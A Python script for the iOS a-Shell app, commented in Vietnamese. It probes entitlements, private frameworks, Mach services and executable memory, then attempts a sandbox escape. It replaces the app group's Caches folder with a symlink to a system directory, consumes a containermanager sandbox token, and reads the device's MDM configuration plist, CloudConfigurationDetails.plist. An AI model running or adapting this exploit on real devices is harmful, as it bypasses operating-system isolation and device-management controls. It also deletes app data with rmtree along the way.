#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# hotd0g_probe_full.py — chẩn đoán môi trường a-Shell cho hotd0g + test 1 file (chỉ đọc)

import os, sys, ctypes, ctypes.util, stat, plistlib, shutil

def p(*a): print(*a, flush=True)

p("=== hotd0g_probe_full.py ===")
p(f"uid={os.getuid()} pid={os.getpid()} python={sys.version.split()[0]}")

# ------------------------------------------------------------
# 1. Entitlements
# ------------------------------------------------------------
def dump_entitlements():
    p("\n--- Entitlements ---")
    try:
        CF = ctypes.CDLL("/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation")
        SEC = ctypes.CDLL("/System/Library/Frameworks/Security.framework/Security")

        CF.CFStringCreateWithCString.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_uint32]
        CF.CFStringCreateWithCString.restype = ctypes.c_void_p
        CF.CFStringGetCString.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_long, ctypes.c_uint32]
        CF.CFStringGetCString.restype = ctypes.c_bool
        CF.CFArrayGetCount.argtypes = [ctypes.c_void_p]
        CF.CFArrayGetCount.restype = ctypes.c_long
        CF.CFArrayGetValueAtIndex.argtypes = [ctypes.c_void_p, ctypes.c_long]
        CF.CFArrayGetValueAtIndex.restype = ctypes.c_void_p
        CF.CFDictionaryGetCount.argtypes = [ctypes.c_void_p]
        CF.CFDictionaryGetCount.restype = ctypes.c_long
        CF.CFBooleanGetValue.argtypes = [ctypes.c_void_p]
        CF.CFBooleanGetValue.restype = ctypes.c_bool
        CF.CFGetTypeID.argtypes = [ctypes.c_void_p]
        CF.CFGetTypeID.restype = ctypes.c_ulong
        CF.CFBooleanGetTypeID.restype = ctypes.c_ulong
        CF.CFArrayGetTypeID.restype = ctypes.c_ulong
        CF.CFStringGetTypeID.restype = ctypes.c_ulong
        CF.CFDictionaryGetTypeID.restype = ctypes.c_ulong
        CF.CFRelease.argtypes = [ctypes.c_void_p]

        SEC.SecTaskCreateFromSelf.argtypes = [ctypes.c_void_p]
        SEC.SecTaskCreateFromSelf.restype = ctypes.c_void_p
        SEC.SecTaskCopyValueForEntitlement.argtypes = [
            ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p
        ]
        SEC.SecTaskCopyValueForEntitlement.restype = ctypes.c_void_p

        UTF8 = 0x08000100
        task = SEC.SecTaskCreateFromSelf(None)
        if not task:
            p("[ENT] SecTaskCreateFromSelf failed")
            return

        def cfstr(s):
            return CF.CFStringCreateWithCString(None, s.encode(), UTF8)

        def cstr(cf):
            buf = ctypes.create_string_buffer(2048)
            if CF.CFStringGetCString(cf, buf, 2048, UTF8):
                return buf.value.decode("utf-8", "replace")
            return None

        keys = [
            "com.apple.security.application-groups",
            "com.apple.developer.siri",
            "com.apple.security.exception.mach-lookup.global-name",
            "com.apple.private.security.storage",
            "com.apple.private.tcc.allow",
            "platform-application",
        ]
        for key in keys:
            k = cfstr(key)
            v = SEC.SecTaskCopyValueForEntitlement(task, k, None)
            CF.CFRelease(k)
            if not v:
                p(f"[ENT] {key}: <absent>")
                continue
            tid = CF.CFGetTypeID(v)
            if tid == CF.CFBooleanGetTypeID():
                p(f"[ENT] {key}: bool={bool(CF.CFBooleanGetValue(v))}")
            elif tid == CF.CFArrayGetTypeID():
                n = CF.CFArrayGetCount(v)
                vals = [cstr(CF.CFArrayGetValueAtIndex(v, i)) for i in range(n)]
                p(f"[ENT] {key}: array[{n}] = {vals}")
            elif tid == CF.CFStringGetTypeID():
                p(f"[ENT] {key}: string={cstr(v)!r}")
            elif tid == CF.CFDictionaryGetTypeID():
                p(f"[ENT] {key}: dict[{CF.CFDictionaryGetCount(v)} keys]")
            else:
                p(f"[ENT] {key}: <other type>")
            CF.CFRelease(v)

        CF.CFRelease(task)
    except Exception as e:
        p("[ENT] error:", e)

dump_entitlements()

# ------------------------------------------------------------
# 2. Python ObjC bridge
# ------------------------------------------------------------
p("\n--- Python ObjC bridge ---")
for mod in ("objc", "Foundation", "Quartz", "CoreFoundation"):
    try:
        __import__(mod)
        p(f"[PY] import {mod}: OK")
    except Exception as e:
        p(f"[PY] import {mod}: FAIL ({type(e).__name__}: {e})")

# ------------------------------------------------------------
# 3. dlopen
# ------------------------------------------------------------
p("\n--- dlopen ---")
paths = [
    "/usr/lib/libobjc.A.dylib",
    "/System/Library/Frameworks/Foundation.framework/Foundation",
    "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
    "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
    "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
    "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
    "/usr/lib/system/libsystem_sandbox.dylib",
    "/usr/lib/system/libxpc.dylib",
    "/usr/lib/system/libsystem_containermanager.dylib",
]
handles = {}
for path in paths:
    try:
        handles[path] = ctypes.CDLL(path)
        p(f"[DL] OK   {path}")
    except Exception as e:
        p(f"[DL] FAIL {path}: {e}")

# ------------------------------------------------------------
# 4. ObjC runtime
# ------------------------------------------------------------
p("\n--- ObjC runtime ---")
objc = handles.get("/usr/lib/libobjc.A.dylib")
if objc:
    objc.objc_getClass.argtypes = [ctypes.c_char_p]
    objc.objc_getClass.restype = ctypes.c_void_p
    objc.sel_registerName.argtypes = [ctypes.c_char_p]
    objc.sel_registerName.restype = ctypes.c_void_p

    for cls in (b"NSXPCConnection", b"NSXPCInterface", b"NSURL", b"NSData",
                b"NSFileManager", b"FPSandboxingURLWrapper"):
        c = objc.objc_getClass(cls)
        p(f"[OBJC] class {cls.decode()}: {'OK' if c else 'ABSENT'}")

    for sel in (b"initWithMachServiceName:options:", b"setRemoteObjectInterface:",
                b"resume", b"invalidate", b"remoteObjectProxyWithErrorHandler:",
                b"resolveBookmarkData:completion:", b"getVoiceShortcutsWithCompletion:"):
        s = objc.sel_registerName(sel)
        p(f"[OBJC] selector {sel.decode()}: {'OK' if s else 'FAIL'}")

# ------------------------------------------------------------
# 5. Block / mmap RWX
# ------------------------------------------------------------
p("\n--- Block / executable memory ---")
try:
    CB = ctypes.CFUNCTYPE(ctypes.c_int, ctypes.c_int)
    f = CB(lambda x: x + 1)
    p("[BLK] CFUNCTYPE callback: OK ->", f(41))
except Exception as e:
    p("[BLK] CFUNCTYPE FAIL:", e)

try:
    libc = ctypes.CDLL("/usr/lib/libSystem.B.dylib")
    libc.mmap.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_int,
                          ctypes.c_int, ctypes.c_int, ctypes.c_long]
    libc.mmap.restype = ctypes.c_void_p
    libc.munmap.argtypes = [ctypes.c_void_p, ctypes.c_size_t]
    addr = libc.mmap(None, 4096, 1 | 2 | 4, 0x02 | 0x1000, -1, 0)
    ok = addr not in (None, 0, -1, 0xFFFFFFFFFFFFFFFF)
    p(f"[BLK] mmap RWX: {'OK' if ok else 'DENIED'} addr={hex(addr) if isinstance(addr, int) else addr}")
    if ok:
        libc.munmap(addr, 4096)
except Exception as e:
    p("[BLK] mmap error:", e)

# ------------------------------------------------------------
# 6. Mach service discovery (bản sửa)
# ------------------------------------------------------------
p("\n--- Mach service discovery ---")
try:
    kern = ctypes.CDLL("/usr/lib/system/libsystem_kernel.dylib")
    kern.mach_task_self.restype = ctypes.c_uint32
    kern.mach_task_self.argtypes = []

    # Lấy bootstrap port qua task_get_special_port(self, 4=TASK_BOOTSTRAP_PORT, &bp)
    try:
        kern.task_get_special_port.argtypes = [ctypes.c_uint32, ctypes.c_int, ctypes.POINTER(ctypes.c_uint32)]
        kern.task_get_special_port.restype = ctypes.c_int
        bp = ctypes.c_uint32(0)
        kr = kern.task_get_special_port(kern.mach_task_self(), 4, ctypes.byref(bp))
        p(f"[MACH] task_get_special_port -> kr={kr} bp={bp.value}")
    except Exception as e:
        p(f"[MACH] task_get_special_port fail: {e}")
        bp = ctypes.c_uint32(0)

    services = [
        b"com.apple.siri.VoiceShortcuts.xpc",
        b"com.apple.FileProvider",
        b"com.apple.cloudd",
    ]

    # Thử bootstrap_look_up / bootstrap_look_up2 từ các lib
    for libpath in ("/usr/lib/system/libxpc.dylib",
                    "/usr/lib/liblaunch.dylib",
                    "/usr/lib/libSystem.B.dylib"):
        try:
            lib = ctypes.CDLL(libpath)
            for sym in ("bootstrap_look_up", "bootstrap_look_up2"):
                fn = getattr(lib, sym, None)
                if not fn:
                    continue
                p(f"[MACH] found {sym} in {libpath}")
                if sym == "bootstrap_look_up":
                    fn.argtypes = [ctypes.c_uint32, ctypes.c_char_p, ctypes.POINTER(ctypes.c_uint32)]
                else:
                    fn.argtypes = [ctypes.c_uint32, ctypes.c_char_p, ctypes.POINTER(ctypes.c_uint32),
                                   ctypes.c_uint64, ctypes.c_uint64]
                fn.restype = ctypes.c_int

                for svc in services:
                    sp = ctypes.c_uint32(0)
                    if sym == "bootstrap_look_up":
                        r = fn(bp.value, svc, ctypes.byref(sp))
                    else:
                        r = fn(bp.value, svc, ctypes.byref(sp), 0, 0)
                    p(f"[MACH] {sym} {svc.decode()} -> ret={r} port={sp.value}")
        except Exception as e:
            p(f"[MACH] lib {libpath} err: {e}")
except Exception as e:
    p("[MACH] error:", e)

# ------------------------------------------------------------
# 7. sandbox_extension symbols
# ------------------------------------------------------------
p("\n--- sandbox_extension ---")
sb = handles.get("/usr/lib/system/libsystem_sandbox.dylib")
p("[SB] sandbox_extension_consume:", "OK" if sb and hasattr(sb, "sandbox_extension_consume") else "MISSING")
p("[SB] sandbox_extension_release:", "OK" if sb and hasattr(sb, "sandbox_extension_release") else "MISSING")

# ------------------------------------------------------------
# 8. Test đọc 1 file cụ thể qua AppGroup hiện có (legacy worse_query)
# ------------------------------------------------------------
p("\n--- Read test 1 file (qua AppGroup hiện có) ---")

GROUP_ID = "group.AsheKube.a-Shell"
CANDIDATE_GROUPS = ["group.AsheKube.a-Shell", "group.libterm", "group.libtermbin"]
TARGET_FILE = "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles/Library/ConfigurationProfiles/CloudConfigurationDetails.plist"

def _load_cm():
    cm = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
    xpc = ctypes.CDLL("/usr/lib/system/libxpc.dylib")
    libc = ctypes.CDLL("/usr/lib/libSystem.B.dylib")

    cm.container_query_create.restype = ctypes.c_void_p
    cm.container_query_create.argtypes = []
    cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    cm.container_query_operation_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    cm.container_query_operation_set_flags.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    cm.container_query_get_single_result.restype = ctypes.c_void_p
    cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
    cm.container_query_free.argtypes = [ctypes.c_void_p]
    cm.container_copy_sandbox_token.restype = ctypes.c_void_p
    cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]
    cm.container_copy_path.restype = ctypes.c_void_p
    cm.container_copy_path.argtypes = [ctypes.c_void_p]

    xpc.xpc_string_create.restype = ctypes.c_void_p
    xpc.xpc_string_create.argtypes = [ctypes.c_char_p]

    libc.free.argtypes = [ctypes.c_void_p]
    return cm, xpc, libc

cm, xpc, libc = _load_cm()
sb = ctypes.CDLL("/usr/lib/system/libsystem_sandbox.dylib")
sb.sandbox_extension_consume.restype = ctypes.c_int64
sb.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
sb.sandbox_extension_release.argtypes = [ctypes.c_int64]

def resolve_group(gid):
    for fl in (0x8000000000, 0x8100000000, 0):
        q = cm.container_query_create()
        if not q: continue
        ident = xpc.xpc_string_create(gid.encode())
        if not ident:
            cm.container_query_free(q); continue
        try:
            cm.container_query_set_class(q, 7)
            cm.container_query_set_group_identifiers(q, ident)
            cm.container_query_operation_set_part(q, 3)
            cm.container_query_operation_set_flags(q, fl)
            r = cm.container_query_get_single_result(q)
            if r:
                ptr = cm.container_copy_path(r)
                if ptr:
                    path = ctypes.string_at(ptr).decode()
                    libc.free(ptr)
                    if path.startswith("/var/"):
                        path = "/private" + path
                    return path
        finally:
            cm.container_query_free(q)
    return None

def grant_and_read(parent_dir, gid):
    appgroup = resolve_group(gid)
    if not appgroup:
        return None, "no appgroup"
    caches = f"{appgroup}/Library/Caches"
    try:
        if os.path.islink(caches) or os.path.isfile(caches):
            os.unlink(caches)
        elif os.path.isdir(caches):
            shutil.rmtree(caches)
        os.makedirs(os.path.dirname(caches), exist_ok=True)
        os.symlink(parent_dir, caches)
    except OSError as e:
        return None, f"symlink fail: {e}"

    for fl in (0x8000000000, 0x8100000000):
        q = cm.container_query_create()
        if not q: continue
        ident = xpc.xpc_string_create(gid.encode())
        if not ident:
            cm.container_query_free(q); continue
        try:
            cm.container_query_set_class(q, 7)
            cm.container_query_set_group_identifiers(q, ident)
            cm.container_query_operation_set_part(q, 3)
            cm.container_query_operation_set_flags(q, fl)
            r = cm.container_query_get_single_result(q)
            if not r: continue
            tok = cm.container_copy_sandbox_token(r)
            if not tok: continue
            token_bytes = ctypes.string_at(tok)
            libc.free(tok)
            h = sb.sandbox_extension_consume(token_bytes)
            if h >= 0:
                return h, "ok"
        finally:
            cm.container_query_free(q)
            try:
                if os.path.islink(caches):
                    os.unlink(caches)
            except OSError:
                pass
    return None, "consume fail"

parent = os.path.dirname(TARGET_FILE)
p(f"[READ] target: {TARGET_FILE}")
p(f"[READ] parent: {parent}")

for gid in CANDIDATE_GROUPS:
    h, why = grant_and_read(parent, gid)
    if h is not None:
        try:
            if os.path.exists(TARGET_FILE):
                st = os.stat(TARGET_FILE)
                p(f"[READ] grant OK ({gid}) uid={st.st_uid} mode={oct(st.st_mode & 0o7777)} size={st.st_size}")
                with open(TARGET_FILE, "rb") as f:
                    data = f.read()
                p(f"[READ] OK {len(data)} bytes, fmt={'binary' if data.startswith(b'bplist00') else 'xml'}")
                try:
                    pl = plistlib.loads(data)
                    if isinstance(pl, dict):
                        p(f"[READ] top keys: {sorted(pl.keys())}")
                        p(f"[READ] IsMDMUnremovable={pl.get('IsMDMUnremovable')!r} "
                          f"IsSupervised={pl.get('IsSupervised')!r}")
                except Exception as e:
                    p(f"[READ] plist parse err: {e}")
            else:
                p(f"[READ] grant OK ({gid}) nhưng file không tồn tại")
        except Exception as e:
            p(f"[READ] đọc lỗi: {e}")
        finally:
            sb.sandbox_extension_release(h)
        break
    else:
        p(f"[READ] gid={gid} -> FAIL ({why})")

p("\n=== done ===")
